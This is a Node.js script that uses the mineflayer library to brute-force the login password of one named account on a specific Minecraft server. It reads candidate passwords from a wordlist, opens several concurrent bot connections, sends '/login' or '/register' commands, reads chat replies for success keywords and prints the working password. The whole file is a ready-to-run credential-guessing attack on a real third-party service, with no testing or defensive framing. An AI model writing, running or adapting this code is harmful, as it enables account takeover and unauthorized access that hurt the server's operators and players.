const mineflayer = require('mineflayer');
const chalk = require('chalk');
const fs = require('fs');

// ===== CONFIGURATION ===== //
const config = {
    SERVER_IP: 'play.haidernetwork.fun',
    SERVER_PORT: 25565,
    PASSWORDS_FILE: 'passwords.txt',
    MC_VERSION: '1.19.4',
    USERNAME: 'OverVeil2',
    MAX_CONCURRENT_BOTS: 3, // ⚠️ Increase carefully
    CONNECTION_TIMEOUT: 8000
};

// ===== LOAD PASSWORDS ===== //
const passwords = fs.readFileSync(config.PASSWORDS_FILE, 'utf8')
    .split('\n')
    .map(p => p.trim())
    .filter(p => p.length > 0);

let currentIndex = 0;
let activeBots = 0;
let found = false;

async function tryNextPassword() {
    if (found || currentIndex >= passwords.length) return;

    const password = passwords[currentIndex++];
    activeBots++;
    console.log(chalk.gray(`[${currentIndex}/${passwords.length}] Trying: "${password}"`));

    const bot = mineflayer.createBot({
        host: config.SERVER_IP,
        port: config.SERVER_PORT,
        username: config.USERNAME,
        version: config.MC_VERSION,
        auth: 'offline'
    });

    const timeout = setTimeout(() => {
        bot.end();
        handleFinish('timeout');
    }, config.CONNECTION_TIMEOUT);

    let decided = false;

    bot.on('message', (message) => {
        const msg = message.toString().toLowerCase();
        console.log(chalk.gray('[Chat]'), msg);

        if (!decided) {
            if (msg.includes('/register')) {
                decided = true;
                setTimeout(() => bot.chat(`/register ${password} ${password}`), 1000);
            } else if (msg.includes('/login')) {
                decided = true;
                setTimeout(() => bot.chat(`/login ${password}`), 1000);
            }
        }

        if (
            msg.includes('logged in') ||
            msg.includes('success') ||
            msg.includes('welcome') ||
            msg.includes('registration successful')
        ) {
            clearTimeout(timeout);
            bot.end();
            found = true;
            console.log(chalk.green(`\n[SUCCESS] Working password: "${password}"`));
            process.exit(0);
        }

        if (
            msg.includes('wrong password') ||
            msg.includes('incorrect') ||
            msg.includes('invalid') ||
            msg.includes('try again') ||
            msg.includes('already registered') ||
            msg.includes('kick')
        ) {
            bot.end();
            handleFinish('fail');
        }
    });

    bot.on('kicked', () => handleFinish('kicked'));
    bot.on('error', () => handleFinish('error'));
    bot.on('end', () => {});

    function handleFinish(reason) {
        clearTimeout(timeout);
        activeBots--;
        if (!found) tryNextPassword(); // continue with next one
    }
}

function runConcurrentBots() {
    for (let i = 0; i < config.MAX_CONCURRENT_BOTS; i++) {
        tryNextPassword();
    }
}

runConcurrentBots();
